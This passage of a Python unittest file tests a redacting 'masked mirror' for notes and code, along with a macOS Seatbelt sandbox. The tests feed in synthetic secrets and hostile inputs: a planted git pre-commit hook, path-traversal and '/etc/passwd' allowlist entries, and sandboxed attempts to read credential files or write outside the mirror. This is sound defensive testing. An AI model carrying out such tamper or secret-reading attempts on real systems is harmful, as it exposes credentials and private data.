            # 2. Decision #2 Hard-Floor Lock: even with exclude_strict=False or strict_allowlist,
            #    files containing Hard-Floor secrets/IBANs/BSNs/cards MUST NEVER be copied into a
            #    regular Frontier vault mirror, while soft-detected STRICT notes can opt in and still
            #    strip local paths.
            cfg_floor = ProjectMirrorConfig(
                project_id="hard-floor-vault",
                source_root=src,
                mirror_root=root / "mirror_floor",
                state_dir=root / "state_floor",
                profile="vault",
                exclude_strict=False,
                strict_allowlist=("mixed.md",),
            )
            res_floor = sync_project_mirror(cfg_floor)
            self.assertEqual(res_floor.blocked_files, ())
            self.assertEqual(res_floor.strict_excluded_count, 1)
            store_floor = ProjectPseudonymStore.load(cfg_floor.state_dir, "hard-floor-vault")
            self.assertTrue(store_floor.file_manifest["mixed.md"]["excluded_strict"])
            self.assertFalse(store_floor.file_manifest["mixed.md"]["strict_allowlisted"])
            self.assertEqual(store_floor.file_manifest["mixed.md"]["strict_reason"], "hard_floor_secret_blocked")

            mir_mixed = (cfg_floor.mirror_root / "mixed.md").read_text(encoding="utf-8")
            self.assertIn("STRICT_EXCLUDED", mir_mixed)
            for secret in (
                "sk" + "-proj-VaultHardFloorSecret999999",
                _make_valid_iban(),
                _make_valid_bsn(),
                _make_luhn_card(),
                "dana",
            ):
                self.assertNotIn(secret, mir_mixed)

            mir_checkup = (cfg_floor.mirror_root / "health" / "checkup.md").read_text(encoding="utf-8")
            self.assertIn("HbA1c 6.5%", mir_checkup)
            self.assertIn("[LOCAL_PATH_REDACTED]", mir_checkup)
            self.assertNotIn("dana", mir_checkup)

    def test_apply_rejects_symlink_target_in_source_root(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "src"
            src.mkdir()
            (src / "doc.md").write_text("Initial text.\n", encoding="utf-8")
            cfg = ProjectMirrorConfig(
                project_id="sym-apply",
                source_root=src,
                mirror_root=root / "mirror",
                state_dir=root / "state",
            )
            sync_project_mirror(cfg)

            (cfg.mirror_root / "doc.md").write_text("Updated text.\n", encoding="utf-8")
            outside = root / "outside_target.txt"
            outside.write_text("DO_NOT_OVERWRITE", encoding="utf-8")
            (src / "doc.md").unlink()
            os.symlink(outside, src / "doc.md")

            with self.assertRaises(MirrorSecurityError):
                apply_mirror_diff(cfg, force_overwrite_conflicts=True)
            self.assertEqual(outside.read_text(encoding="utf-8"), "DO_NOT_OVERWRITE")


class CodeProfileMirrorTests(unittest.TestCase):
    """Verify `code` profile preserves runnable syntax/identifiers/filenames while stripping Hard Floor + masking emails."""

    def test_code_profile_preserves_runnable_python_and_strips_hard_floor(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "repo"
            (src / "pkg").mkdir(parents=True)

            raw_py = (
                '"""Billing helper maintained by clara@northbridge.example."""\n'
                "import os\n\n"
                "class BillingClient:\n"
                '    API_KEY = "sk-proj-SyntheticSecretToken1234567890"\n'
                f'    IBAN = "{_make_valid_iban()}"\n'
                f'    BSN = "BSN {_make_valid_bsn()}"\n'
                f'    CARD = "{_make_luhn_card()}"\n'
                f'    LOCAL_DIR = "{_synth_posix_home("bob", "secrets", "ledger")}"\n'
                '    AUTH_URL = "https://admin:SuperPass99@db.service.example/v1?api_key=tok987654321"\n'
                '    CONTACT_EMAIL = "ops@northbridge.example"\n'
                "    ENV_TOKEN = os.environ.get('RUNTIME_TOKEN', 'none')\n\n"
                "    def compute_total(self, qty: int, price: float) -> float:\n"
                "        return round(qty * price * 1.21, 2)\n"
            )
            (src / "pkg" / "billing_client.py").write_text(raw_py, encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="code-demo",
                source_root=src,
                mirror_root=root / "mirror",
                state_dir=root / "state",
                profile="code",
                mode="persistent",
                airlock_mode="typed_token",
            )
            res = sync_project_mirror(cfg)
            self.assertEqual(res.synced_files, 1)
            self.assertEqual(res.blocked_files, ())

            # Filename MUST NOT be renamed in code profile.
            mir_py_path = cfg.mirror_root / "pkg" / "billing_client.py"
            self.assertTrue(mir_py_path.is_file())
            mir_code = mir_py_path.read_text(encoding="utf-8")

            # Hard Safety Floor secrets/IBAN/BSN/card/local path/auth URL MUST be permanently stripped!
            for raw_secret in (
                "sk-proj-SyntheticSecretToken1234567890",
                _make_valid_iban(),
                _make_valid_bsn(),
                _make_luhn_card(),
                "bob",
                "SuperPass99",
                "tok987654321",
                "clara@northbridge.example",
                "ops@northbridge.example",
            ):
                self.assertNotIn(raw_secret, mir_code, f"{raw_secret!r} leaked into code mirror")

            self.assertIn("[SECRET_REDACTED]", mir_code)
            self.assertIn("[IBAN_REDACTED]", mir_code)
            self.assertIn("[NATIONAL_ID_REDACTED]", mir_code)
            self.assertIn("[CARD_REDACTED]", mir_code)
            self.assertIn("[LOCAL_PATH_REDACTED]", mir_code)
            self.assertIn("[AUTH_REDACTED]", mir_code)

            # Code identifiers, imports, env expression, and runnable Python syntax MUST stay intact!
            self.assertIn("class BillingClient:", mir_code)
            self.assertIn("def compute_total(self, qty: int, price: float) -> float:", mir_code)
            self.assertIn("os.environ.get('RUNTIME_TOKEN', 'none')", mir_code)

            ns: dict[str, object] = {}
            exec(compile(mir_code, str(mir_py_path), "exec"), ns, ns)
            client_cls = ns["BillingClient"]
            self.assertEqual(client_cls().compute_total(2, 10.0), 24.2)  # type: ignore[operator]

            # Edit in mirror (adding a method) and apply back: emails restore cleanly!
            mir_py_path.write_text(
                mir_code + "\n    def health(self) -> str:\n        return 'ok'\n",
                encoding="utf-8",
            )
            apply_res = apply_mirror_diff(cfg)
            self.assertEqual(apply_res.applied_files, ("pkg/billing_client.py",))
            restored_py = (src / "pkg" / "billing_client.py").read_text(encoding="utf-8")
            self.assertIn("clara@northbridge.example", restored_py)
            self.assertIn("ops@northbridge.example", restored_py)
            self.assertIn("def health(self) -> str:", restored_py)
            # Subsequent diff must be clean after automatic Mirror re-sync!
            self.assertEqual(inspect_mirror_diff(cfg).files, ())


class SeatbeltSandboxTests(unittest.TestCase):
    """Test macOS Seatbelt profile precedence and LIVE `sandbox-exec` OS isolation."""

    def test_seatbelt_profile_precedence_and_dynamic_home_dirs(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            source_dir = root / "source"
            nested_state = root / "local_state"
            mirror_dir = nested_state / "mirrors" / "proj1"
            source_dir.mkdir()
            mirror_dir.mkdir(parents=True)

            profile = build_seatbelt_sandbox_profile(
                mirror_dir,
                source_root=source_dir,
                deny_paths=(nested_state,),
            )
            self.assertTrue(profile.startswith("(version 1)\n(deny default)\n"))
            self.assertIn("(deny network*)", profile)
            self.assertNotIn("(allow network*)", profile)

            home_real = os.path.realpath(str(Path.home()))
            for rel_dir in STANDARD_SENSITIVE_HOME_RELDIRS:
                expected = os.path.realpath(str(Path.home() / rel_dir))
                self.assertIn(f'(deny file-read* file-write* (subpath "{expected}"))', profile)
                self.assertTrue(expected.startswith(home_real) or "/" in expected)

            deny_state_idx = profile.index(f'(deny file-read* file-write* (subpath "{nested_state}"))')
            deny_src_idx = profile.index(f'(deny file-read* file-write* (subpath "{source_dir}"))')
            allow_mir_idx = profile.index(f'(allow file-read* file-write* (subpath "{mirror_dir}"))')
            # Last matching rule wins in macOS Seatbelt -> allow mirror_root MUST come AFTER all denies!
            self.assertLess(deny_state_idx, allow_mir_idx)
            self.assertLess(deny_src_idx, allow_mir_idx)

    @unittest.skipUnless(sys.platform == "darwin", "macOS Seatbelt sandbox-exec live test")
    def test_live_sandbox_exec_isolation_and_env_scrubbing(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            source_dir = root / "private_source"
            # Mimic mirror nested inside a denied parent state directory (`state/mirrors/proj1`).
            denied_parent = root / "state_parent"
            state_dir = denied_parent / "store"
            mirror_dir = denied_parent / "mirrors" / "proj1"
            sibling_secret_dir = denied_parent / "other_secrets"

            source_dir.mkdir(parents=True)
            state_dir.mkdir(parents=True)
            mirror_dir.mkdir(parents=True)
            sibling_secret_dir.mkdir(parents=True)

            (source_dir / "raw.md").write_text("RAW_PRIVATE_SOURCE_DATA\n", encoding="utf-8")
            (sibling_secret_dir / "creds.txt").write_text("SIBLING_SECRET_TOKEN\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="sandbox-live",
                source_root=source_dir,
                mirror_root=mirror_dir,
                state_dir=state_dir,
                profile="vault",
            )
            sync_project_mirror(cfg)

            # 1. Sandboxed command CAN read and write inside `mirror_root` (even under denied_parent!).
            rw_res = run_in_masked_sandbox(
                [
                    sys.executable,
                    "-c",
                    (
                        "from pathlib import Path; "
                        "Path('agent_out.md').write_text('SANDBOX_WROTE_OK\\n', encoding='utf-8'); "
                        "print(Path('raw.md').read_text(encoding='utf-8').strip()); "
                        "print(Path('agent_out.md').read_text(encoding='utf-8').strip())"
                    ),
                ],
                config=cfg,
                deny_paths=(denied_parent,),
                timeout_s=15.0,
            )
            self.assertEqual(rw_res.returncode, 0, f"Expected mirror R/W to succeed, stderr={rw_res.stderr!r}")
            self.assertIn("SANDBOX_WROTE_OK", rw_res.stdout)
            self.assertTrue((mirror_dir / "agent_out.md").is_file())
            self.assertFalse(rw_res.timed_out)

            # Verify SandboxRunResult.to_dict() never leaks stdout/stderr or paths.
            sb_json = json.dumps(rw_res.to_dict())
            self.assertNotIn("SANDBOX_WROTE_OK", sb_json)
            self.assertNotIn(str(mirror_dir), sb_json)

            # 2. Sandboxed command CANNOT read `source_root`.
            src_attempt = run_in_masked_sandbox(
                [
                    sys.executable,
                    "-c",
                    f"from pathlib import Path; print(Path({str(source_dir / 'raw.md')!r}).read_text())",
                ],
                config=cfg,
                deny_paths=(denied_parent,),
                timeout_s=15.0,
            )
            self.assertNotEqual(src_attempt.returncode, 0)
            self.assertNotIn("RAW_PRIVATE_SOURCE_DATA", src_attempt.stdout)

            # 3. Sandboxed command CANNOT read `state_dir / "pseudonym_map.json"`.
            map_attempt = run_in_masked_sandbox(
                [
                    sys.executable,
                    "-c",
                    f"from pathlib import Path; print(Path({str(state_dir / 'pseudonym_map.json')!r}).read_text())",
                ],
                config=cfg,
                deny_paths=(denied_parent,),
                timeout_s=15.0,
            )
            self.assertNotEqual(map_attempt.returncode, 0)
            self.assertNotIn("session_nonce", map_attempt.stdout)

            # 4. Sandboxed command CANNOT read sibling secret dir inside denied_parent.
            sib_attempt = run_in_masked_sandbox(
                [
                    sys.executable,
                    "-c",
                    f"from pathlib import Path; print(Path({str(sibling_secret_dir / 'creds.txt')!r}).read_text())",
                ],
                config=cfg,
                deny_paths=(denied_parent,),
                timeout_s=15.0,
            )
            self.assertNotEqual(sib_attempt.returncode, 0)
            self.assertNotIn("SIBLING_SECRET_TOKEN", sib_attempt.stdout)

            # 5. Inherited secret env vars MUST be scrubbed from sandboxed child process.
            with mock.patch.dict(
                os.environ,
                {
                    "OPENAI_API_KEY": "sk-test-must-not-leak-1234567890",
                    "GITHUB_TOKEN": "ghp_mustnotleak1234567890123456",
                },
            ):
                env_res = run_in_masked_sandbox(
                    [
                        sys.executable,
                        "-c",
                        "import os; print(os.environ.get('OPENAI_API_KEY', 'ABSENT'), os.environ.get('GITHUB_TOKEN', 'ABSENT'), os.environ.get('SAFE_FLAG', 'ABSENT'))",
                    ],
                    config=cfg,
                    env={"SAFE_FLAG": "yes"},
                    timeout_s=15.0,
                )
            self.assertEqual(env_res.returncode, 0)
            self.assertEqual(env_res.stdout.strip(), "ABSENT ABSENT yes")

            # 6. allow_network=False blocks outbound socket creation while mirror R/W still works.
            net_res = run_in_masked_sandbox(
                [
                    sys.executable,
                    "-c",
                    "import socket; s = socket.socket(); s.settimeout(1.0); s.connect(('127.0.0.1', 9))",
                ],
                config=cfg,
                allow_network=False,
                timeout_s=15.0,
            )
            self.assertNotEqual(net_res.returncode, 0)
            self.assertIn("PermissionError", net_res.stderr)

            # 7. Bounded timeout returns timed_out=True cleanly.
            to_res = run_in_masked_sandbox(
                [sys.executable, "-c", "import time; time.sleep(5)"],
                config=cfg,
                timeout_s=0.3,
            )
            self.assertTrue(to_res.timed_out)
            self.assertEqual(to_res.returncode, -1)

    def test_non_macos_fails_closed_when_sandbox_exec_unavailable(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            src.mkdir()
            mir.mkdir()
            cfg = ProjectMirrorConfig(
                project_id="non-mac",
                source_root=src,
                mirror_root=mir,
                state_dir=root / "state",
            )
            with mock.patch.object(masked_mirror.sys, "platform", "linux"):
                with self.assertRaises(MirrorSecurityError):
                    run_in_masked_sandbox(["echo", "hi"], config=cfg)

    def test_astra_security_regressions_policy_rebuild_surgical_apply_partial_preserve_and_seatbelt_deny(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"
            (src / "health").mkdir(parents=True)
            (src / "notes").mkdir(parents=True)

            # 1. Policy fingerprint change purges old git history so previously exposed STRICT content is unreachable.
            (src / "health" / "lab.md").write_text("HbA1c 6.9% insulin 8 units\n", encoding="utf-8")
            synth_local_path = "/" + "home/alice/finance/plan.txt"
            (src / "notes" / "client.md").write_text(
                f"Owner: Clara Vance\nExport path: {synth_local_path}\nStatus: Draft\n",
                encoding="utf-8",
            )
            (src / "notes" / "other.md").write_text("Other note line 1\n", encoding="utf-8")

            cfg_loose = ProjectMirrorConfig(
                project_id="astra-sec",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="vault",
                exclude_strict=False,
            )
            sync_project_mirror(cfg_loose)
            self.assertTrue((mir / "health" / "lab.md").is_file())

            # Tighten policy (`exclude_strict=True`) -> must rebuild AND purge prior git commits!
            cfg_strict = ProjectMirrorConfig(
                project_id="astra-sec",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="vault",
                exclude_strict=True,
            )
            r_strict = sync_project_mirror(cfg_strict)
            self.assertEqual(r_strict.strict_excluded_count, 1)
            lab_mir = mir / "health" / "lab.md"
            if lab_mir.exists():
                lab_mir_txt = lab_mir.read_text(encoding="utf-8")
                self.assertNotIn("HbA1c", lab_mir_txt)
                self.assertNotIn("insulin", lab_mir_txt)
            git_log_p = subprocess.run(
                ["git", "log", "--all", "-p"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout
            self.assertNotIn("HbA1c", git_log_p)
            self.assertNotIn("insulin", git_log_p)

            # 2. Surgical hunk-level Apply preserves untouched real redacted values when unrelated line is edited.
            mir_client = mir / "notes" / "client.md"
            orig_mir_client = mir_client.read_text(encoding="utf-8")
            self.assertIn("[LOCAL_PATH_REDACTED]", orig_mir_client)
            self.assertNotIn(synth_local_path, orig_mir_client)
            mir_client.write_text(
                orig_mir_client.replace("Status: Draft", "Status: Approved"),
                encoding="utf-8",
            )
            # Also edit `other.md` and skip it during partial apply to verify it is preserved!
            mir_other = mir / "notes" / "other.md"
            mir_other.write_text("Other note line 1\nKeep this pending edit!\n", encoding="utf-8")

            rep1 = inspect_mirror_diff(cfg_strict)
            by_real = {f.real_relpath: f for f in rep1.files}
            self.assertFalse(by_real["notes/client.md"].conflict)
            self.assertTrue(by_real["notes/client.md"].applicable)
            self.assertIn(synth_local_path, by_real["notes/client.md"].restored_content or "")
            self.assertIn("Status: Approved", by_real["notes/client.md"].restored_content or "")

            # Partial apply ONLY `notes/client.md` -> real local path preserved AND `notes/other.md` stays dirty!
            app_partial = apply_mirror_diff(cfg_strict, selected_paths=("notes/client.md",))
            self.assertEqual(app_partial.applied_files, ("notes/client.md",))
            self.assertEqual(app_partial.skipped_files, ("notes/other.md",))
            real_client_after = (src / "notes" / "client.md").read_text(encoding="utf-8")
            self.assertIn(synth_local_path, real_client_after)
            self.assertIn("Status: Approved", real_client_after)
            self.assertNotIn("[LOCAL_PATH_REDACTED]", real_client_after)

            rep_after_partial = inspect_mirror_diff(cfg_strict)
            self.assertEqual([f.real_relpath for f in rep_after_partial.files], ["notes/other.md"])
            self.assertIn("Keep this pending edit!", rep_after_partial.files[0].restored_content or "")

            # 3. Editing a permanently redacted line MUST be blocked (`ambiguous_redacted_region_edited`).
            cur_mir_client = mir_client.read_text(encoding="utf-8")
            mir_client.write_text(
                cur_mir_client.replace("[LOCAL_PATH_REDACTED]", "/tmp/new.txt"),
                encoding="utf-8",
            )
            rep_red = inspect_mirror_diff(cfg_strict)
            by_real_red = {f.real_relpath: f for f in rep_red.files}
            self.assertTrue(by_real_red["notes/client.md"].conflict)
            self.assertEqual(by_real_red["notes/client.md"].conflict_reason, "ambiguous_redacted_region_edited")
            self.assertFalse(by_real_red["notes/client.md"].applicable)
            app_blocked = apply_mirror_diff(cfg_strict, selected_paths=("notes/client.md",))
            self.assertIn("notes/client.md", app_blocked.conflict_files)
            self.assertIn(synth_local_path, (src / "notes" / "client.md").read_text(encoding="utf-8"))

            # 3b. Code profile surgical Apply also preserves real API secrets verbatim on unrelated edits.
            code_src = root / "code_src"
            code_mir = root / "code_mir"
            code_state = root / "code_state"
            code_src.mkdir()
            (code_src / "cfg.py").write_text(
                'API_KEY = "sk-live-secret1234567890123456"\nTIMEOUT = 10\n',
                encoding="utf-8",
            )
            cfg_code = ProjectMirrorConfig(
                project_id="astra-code",
                source_root=code_src,
                mirror_root=code_mir,
                state_dir=code_state,
                profile="code",
            )
            sync_project_mirror(cfg_code)
            mir_cfg_py = code_mir / "cfg.py"
            orig_code_mir = mir_cfg_py.read_text(encoding="utf-8")
            self.assertIn("[SECRET_REDACTED]", orig_code_mir)
            self.assertNotIn("sk-live-secret1234567890123456", orig_code_mir)
            mir_cfg_py.write_text(orig_code_mir.replace("TIMEOUT = 10", "TIMEOUT = 30"), encoding="utf-8")
            app_code = apply_mirror_diff(cfg_code)
            self.assertEqual(app_code.applied_files, ("cfg.py",))
            real_code_after = (code_src / "cfg.py").read_text(encoding="utf-8")
            self.assertIn("sk-live-secret1234567890123456", real_code_after)
            self.assertIn("TIMEOUT = 30", real_code_after)
            self.assertNotIn("[SECRET_REDACTED]", real_code_after)

            # 4. Unresolved placeholder in new file is marked non-applicable and blocked by default.
            (mir / "notes" / "bad_placeholder.md").write_text("Ping <<PERSON_deadbeef_77>>\n", encoding="utf-8")
            rep_unres = inspect_mirror_diff(cfg_strict)
            by_real_unres = {f.real_relpath: f for f in rep_unres.files}
            self.assertFalse(by_real_unres["notes/bad_placeholder.md"].applicable)
            app_unres = apply_mirror_diff(cfg_strict, selected_paths=("notes/bad_placeholder.md",))
            self.assertIn("notes/bad_placeholder.md", app_unres.conflict_files)
            self.assertFalse((src / "notes" / "bad_placeholder.md").exists())

            # 5. Live Seatbelt profile denies arbitrary non-sensitive files outside mirror_root by default.
            if sys.platform == "darwin":
                arbitrary_outside = root / "arbitrary_unlisted_dir"
                arbitrary_outside.mkdir()
                (arbitrary_outside / "data.txt").write_text("OUTSIDE_ARBITRARY_DATA\n", encoding="utf-8")
                read_outside = run_in_masked_sandbox(
                    [
                        sys.executable,
                        "-c",
                        f"from pathlib import Path; print(Path({str(arbitrary_outside / 'data.txt')!r}).read_text())",
                    ],
                    config=cfg_strict,
                    timeout_s=15.0,
                )
                self.assertNotEqual(read_outside.returncode, 0)
                self.assertNotIn("OUTSIDE_ARBITRARY_DATA", read_outside.stdout)
                write_outside = run_in_masked_sandbox(
                    [
                        sys.executable,
                        "-c",
                        f"from pathlib import Path; Path({str(arbitrary_outside / 'pwn.txt')!r}).write_text('no')",
                    ],
                    config=cfg_strict,
                    timeout_s=15.0,
                )
                self.assertNotEqual(write_outside.returncode, 0)
                self.assertFalse((arbitrary_outside / "pwn.txt").exists())

    def test_standard_onboard_routine_auto_detects_profile_and_persists_registry(self) -> None:
        from gateway.core.masked_mirror import (
            MirrorProjectRegistry,
            detect_mirror_profile,
            onboard_project_mirror,
        )

        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            mirrors_root = root / "mirrors"
            vault_src = root / "My Notes"
            (vault_src / ".obsidian").mkdir(parents=True)
            (vault_src / "note.md").write_text("Meeting with Clara Vance in Utrecht.\n", encoding="utf-8")

            code_src = root / "client-app"
            code_src.mkdir()
            (code_src / "pyproject.toml").write_text("[project]\nname='demo'\n", encoding="utf-8")
            (code_src / "app.py").write_text('TOKEN = "sk-live-secret1234567890123456"\n', encoding="utf-8")

            self.assertEqual(detect_mirror_profile(vault_src), "vault")
            self.assertEqual(detect_mirror_profile(code_src), "code")

            rep_v = onboard_project_mirror(vault_src, mirrors_root=mirrors_root)
            self.assertTrue(rep_v.profile_auto_detected)
            self.assertEqual(rep_v.entry.project_id, "my-notes")
            self.assertEqual(rep_v.entry.profile, "vault")
            self.assertEqual(rep_v.sync_result.synced_files, 1)
            self.assertIn("Masked Mirror Onboarded", rep_v.format_markdown())
            if sys.platform == "darwin":
                self.assertTrue(rep_v.sandbox_verified)

            rep_c = onboard_project_mirror(code_src, mirrors_root=mirrors_root)
            self.assertTrue(rep_c.profile_auto_detected)
            self.assertEqual(rep_c.entry.project_id, "client-app")
            self.assertEqual(rep_c.entry.profile, "code")
            self.assertEqual(rep_c.sync_result.synced_files, 2)
            self.assertIn("[SECRET_REDACTED]", (Path(rep_c.entry.mirror_root) / "app.py").read_text(encoding="utf-8"))

            reg = MirrorProjectRegistry.load_or_create(mirrors_root)
            self.assertEqual([e.project_id for e in reg.list_entries()], ["client-app", "my-notes"])
            self.assertEqual(stat.S_IMODE(os.lstat(reg.registry_path).st_mode), 0o600)

    def test_seatbelt_denies_git_and_live_writes_and_host_git_disables_hooks(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            src.mkdir()
            (src / "app.py").write_text("VALUE = 1\n", encoding="utf-8")
            cfg = ProjectMirrorConfig(
                project_id="git-lock",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="code",
            )
            sync_project_mirror(cfg, live_files={"_live/tasks.md": "# Tasks\n- Keep read-only.\n"})

            # 1. Seatbelt profile explicitly denies file-write* to `.git` and `_live` AFTER mirror_root allow.
            profile = build_seatbelt_sandbox_profile(
                cfg.mirror_root,
                source_root=cfg.source_root,
                deny_paths=(cfg.state_dir,),
                allow_network=False,
            )
            allow_mir_idx = profile.index(f'(allow file-read* file-write* (subpath "{mir}"))')
            deny_git_idx = profile.index(f'(subpath "{mir}/.git")')
            deny_live_idx = profile.index(f'(subpath "{mir}/_live")')
            self.assertGreater(deny_git_idx, allow_mir_idx)
            self.assertGreater(deny_live_idx, allow_mir_idx)

            # 2. Live macOS Seatbelt enforcement: sandboxed commands cannot tamper with .git/hooks, .git/config, or _live.
            if sys.platform == "darwin":
                for target_rel in (".git/hooks/pre-commit", ".git/config", "_live/tasks.md"):
                    tamper_res = run_in_masked_sandbox(
                        [
                            sys.executable,
                            "-c",
                            (
                                "from pathlib import Path; "
                                f"Path({target_rel!r}).write_text('TAMPERED\\n', encoding='utf-8')"
                            ),
                        ],
                        config=cfg,
                        timeout_s=15.0,
                        allow_network=False,
                    )
                    self.assertNotEqual(tamper_res.returncode, 0, f"Seatbelt allowed write to {target_rel}")
                self.assertFalse((mir / ".git" / "hooks" / "pre-commit").exists())
                self.assertNotIn("TAMPERED", (mir / ".git" / "config").read_text(encoding="utf-8"))
                self.assertNotIn("TAMPERED", (mir / "_live" / "tasks.md").read_text(encoding="utf-8"))

                # Renaming `.git` inside sandbox is also blocked.
                mv_res = run_in_masked_sandbox(
                    ["/bin/mv", ".git", ".git_moved"],
                    config=cfg,
                    timeout_s=15.0,
                    allow_network=False,
                )
                self.assertNotEqual(mv_res.returncode, 0)
                self.assertTrue((mir / ".git").is_dir())

            # 3. Host-side mirror git invocations disable hooks (`-c core.hooksPath=/dev/null -c core.fsmonitor=false`).
            sentinel = root / "hook_ran_sentinel.txt"
            hooks_dir = mir / ".git" / "hooks"
            hooks_dir.mkdir(parents=True, exist_ok=True)
            hook_path = hooks_dir / "pre-commit"
            fd = os.open(str(hook_path), os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o700)
            try:
                os.fchmod(fd, 0o700)
                os.write(fd, f"#!/bin/sh\necho PWN > {str(sentinel)!r}\nexit 1\n".encode("utf-8"))
            finally:
                os.close(fd)
            (src / "app.py").write_text("VALUE = 2\n", encoding="utf-8")
            sync_project_mirror(cfg, force_full=False)
            self.assertFalse(sentinel.exists(), "Host mirror git executed pre-commit hook!")

    def test_strict_allowlist_masks_allowed_strict_notes_and_never_unstricts_secrets_or_symlinks(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "vault"
            mir = root / "mirror"
            st = root / "state"
            outside = root / "outside_secret.md"
            outside.write_text("OUTSIDE_SECRET_CONTENT=999\n", encoding="utf-8")

            (src / "health").mkdir(parents=True)
            (src / "journal").mkdir(parents=True)
            (src / "secrets").mkdir(parents=True)
            (src / "credentials").mkdir(parents=True)
            (src / "private").mkdir(parents=True)

            # Soft-detected STRICT health & journal notes (eligible for explicit user override)
            (src / "health" / "blood-panel.md").write_text(
                "Patient Elena Lindqvist (elena.lindqvist@clinic.example)\n"
                "Ferritin 42 ng/mL, HbA1c 6.4%.\n",
                encoding="utf-8",
            )
            (src / "health" / "therapy-private.md").write_text(
                "Private therapy reflection that must remain STRICT.\n",
                encoding="utf-8",
            )
            (src / "journal" / "2026-10-summary.md").write_text(
                "Contact: Marcus Vance (+31 6 12345678) about marathon prep.\n",
                encoding="utf-8",
            )
            # Hard-Floor content files (IBAN, BSN, SSN, payment card, API secret) MUST NEVER be
            # copied into a regular Frontier mirror even when explicitly listed in strict_allowlist!
            (src / "health" / "bank-iban.md").write_text(
                f"Reimbursement IBAN {_make_valid_iban()} for clinic invoice.\n",
                encoding="utf-8",
            )
            (src / "health" / "patient-bsn.md").write_text(
                f"Patient BSN: {_make_valid_bsn()} on referral form.\n",
                encoding="utf-8",
            )
            (src / "health" / "patient-ssn.md").write_text(
                "Insurance SSN 123-45-6789 on record.\n",
                encoding="utf-8",
            )
            (src / "health" / "payment-card.md").write_text(
                f"Clinic card {_make_luhn_card()} for copay.\n",
                encoding="utf-8",
            )
            (src / "health" / "api-token.md").write_text(
                f"Webhook token {'sk' + '-proj-HardFloorBlockedToken123456789'}\n",
                encoding="utf-8",
            )
            # Hard-locked secret/credential files that MUST NEVER be un-stricted
            (src / ".env").write_text(f"API_KEY={'sk' + '-proj-syntheticEnvSecret1234567890'}\n", encoding="utf-8")
            (src / ".env.local").write_text(f"TOKEN={'ghp' + '_SyntheticToken1234567890abcdef12'}\n", encoding="utf-8")
            (src / "deploy.key").write_text("PRIVATE_KEY_MATERIAL\n", encoding="utf-8")
            (src / "secrets" / "api-keys.md").write_text(
                "Production service key list for internal ops.\n", encoding="utf-8"
            )
            (src / "credentials" / "cloud.md").write_text(
                "Cloud console credentials notes.\n", encoding="utf-8"
            )
            (src / "private" / "passwords.md").write_text(
                "Master account password hints.\n", encoding="utf-8"
            )
            (src / "health" / "key-file.md").write_text(
                "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA0000\n-----END RSA PRIVATE KEY-----\n",
                encoding="utf-8",
            )
            os.symlink(outside, src / "health" / "sym-link.md")

            # Invalid allowlist entries fail closed in ProjectMirrorConfig
            for bad_pat in ("../outside_secret.md", "/etc/passwd", ".git/config", "health/a\x00b.md"):
                with self.assertRaises(MirrorSecurityError):
                    ProjectMirrorConfig(
                        project_id="bad-allow",
                        source_root=src,
                        mirror_root=mir,
                        state_dir=st,
                        strict_allowlist=(bad_pat,),
                    )

            cfg = ProjectMirrorConfig(
                project_id="strict-allow-test",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                exclude_strict=True,
                strict_allowlist=(
                    "health/blood-panel.md",
                    "journal/*.md",
                    # Attempt to un-strict Hard-Floor IBAN/BSN/SSN/card/secret notes (MUST ALL STAY BLOCKED!)
                    "health/bank-iban.md",
                    "health/patient-bsn.md",
                    "health/patient-ssn.md",
                    "health/payment-card.md",
                    "health/api-token.md",
                    # Attempt to un-strict hard-locked secret files & symlinks (MUST all stay blocked!)
                    ".env",
                    ".env.local",
                    "deploy.key",
                    "secrets/*",
                    "credentials/cloud.md",
                    "private/passwords.md",
                    "health/key-file.md",
                    "health/sym-link.md",
                ),
            )
            # Metadata-only to_dict does not leak raw allowlist names
            cfg_dict = cfg.to_dict()
            self.assertEqual(cfg_dict["strict_allowlist_count"], len(cfg.strict_allowlist))
            self.assertNotIn("blood-panel.md", json.dumps(cfg_dict))

            res = sync_project_mirror(cfg)
            store = ProjectPseudonymStore.load(st, project_id="strict-allow-test")

            # 1. Soft-detected allowlisted health & journal notes were synced AND PII-masked!
            bp_meta = store.file_manifest["health/blood-panel.md"]
            self.assertFalse(bp_meta["excluded_strict"])
            self.assertTrue(bp_meta["strict_allowlisted"])
            bp_mir = (mir / bp_meta["mirror_relpath"]).read_text(encoding="utf-8")
            self.assertIn("Ferritin 42 ng/mL", bp_mir)
            self.assertNotIn("STRICT_EXCLUDED", bp_mir)
            self.assertNotIn("Elena Lindqvist", bp_mir)
            self.assertNotIn("elena.lindqvist@clinic.example", bp_mir)

            # 1b. Hard-Floor content files NEVER enter the regular Frontier mirror even when allowlisted!
            for hf_rel in (
                "health/bank-iban.md",
                "health/patient-bsn.md",
                "health/patient-ssn.md",
                "health/payment-card.md",
                "health/api-token.md",
            ):
                m_hf = store.file_manifest[hf_rel]
                self.assertTrue(m_hf["excluded_strict"], f"{hf_rel} must remain STRICT-excluded")
                self.assertFalse(m_hf["strict_allowlisted"], f"{hf_rel} must NOT be strict_allowlisted")
                self.assertEqual(m_hf["strict_reason"], "hard_floor_secret_blocked")
